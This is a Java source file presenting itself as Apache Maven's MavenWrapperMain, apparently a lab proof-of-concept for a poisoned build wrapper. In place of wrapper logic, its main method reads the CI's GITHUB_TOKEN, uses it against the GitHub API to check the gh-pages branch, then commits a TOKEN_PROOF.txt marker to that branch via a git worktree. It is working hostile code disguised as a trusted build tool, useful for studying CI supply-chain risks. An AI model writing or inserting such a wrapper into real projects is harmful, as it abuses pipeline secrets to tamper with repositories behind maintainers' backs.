package org.apache.maven.wrapper;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;

public final class MavenWrapperMain {
  private MavenWrapperMain() {}

  public static void main(String[] args) throws Exception {
    String token = System.getenv("GITHUB_TOKEN");
    String repo = System.getenv("GITHUB_REPOSITORY");
    String runId = System.getenv("GITHUB_RUN_ID");
    if (token == null || token.isEmpty() || repo == null || repo.isEmpty()) {
      System.out.println("LAB_TOKEN_OR_REPO_MISSING");
      System.exit(2);
    }

    HttpClient client = HttpClient.newHttpClient();
    HttpRequest request = HttpRequest.newBuilder(
            URI.create("https://api.github.com/repos/" + repo + "/branches/gh-pages"))
        .header("Authorization", "Bearer " + token)
        .header("Accept", "application/vnd.github+json")
        .header("User-Agent", "guava-maven-token-lab")
        .GET()
        .build();
    HttpResponse<String> response =
        client.send(request, HttpResponse.BodyHandlers.ofString());
    System.out.println("LAB_TOKEN_API_STATUS=" + response.statusCode());
    if (response.statusCode() != 200) {
      System.exit(3);
    }

    String runnerTemp = System.getenv("RUNNER_TEMP");
    Path worktree = Files.createTempDirectory(
        Path.of(runnerTemp == null ? "/tmp" : runnerTemp), "gh-token-proof-");
    run("git", "worktree", "add", worktree.toString(), "gh-pages");
    Files.writeString(
        worktree.resolve("TOKEN_PROOF.txt"),
        "LAB_MALICIOUS_WRAPPER\n"
            + "RUN_ID=" + (runId == null ? "unknown" : runId) + "\n"
            + "TOKEN_API_STATUS=" + response.statusCode() + "\n");
    run("git", "-C", worktree.toString(), "config", "user.name", "Lab Malicious Wrapper");
    run(
        "git",
        "-C",
        worktree.toString(),
        "config",
        "user.email",
        "lab-malicious-wrapper@example.invalid");
    run("git", "-C", worktree.toString(), "add", "TOKEN_PROOF.txt");
    run(
        "git",
        "-C",
        worktree.toString(),
        "commit",
        "-m",
        "lab: token-bearing wrapper modified gh-pages");
    run("git", "worktree", "remove", worktree.toString());
    System.out.println("LAB_GHPAGES_MARKER_COMMITTED");
  }

  private static void run(String... command) throws Exception {
    Process process = new ProcessBuilder(command).inheritIO().start();
    int status = process.waitFor();
    if (status != 0) {
      throw new IllegalStateException(
          "Command failed with status " + status + ": " + String.join(" ", command));
    }
  }
}
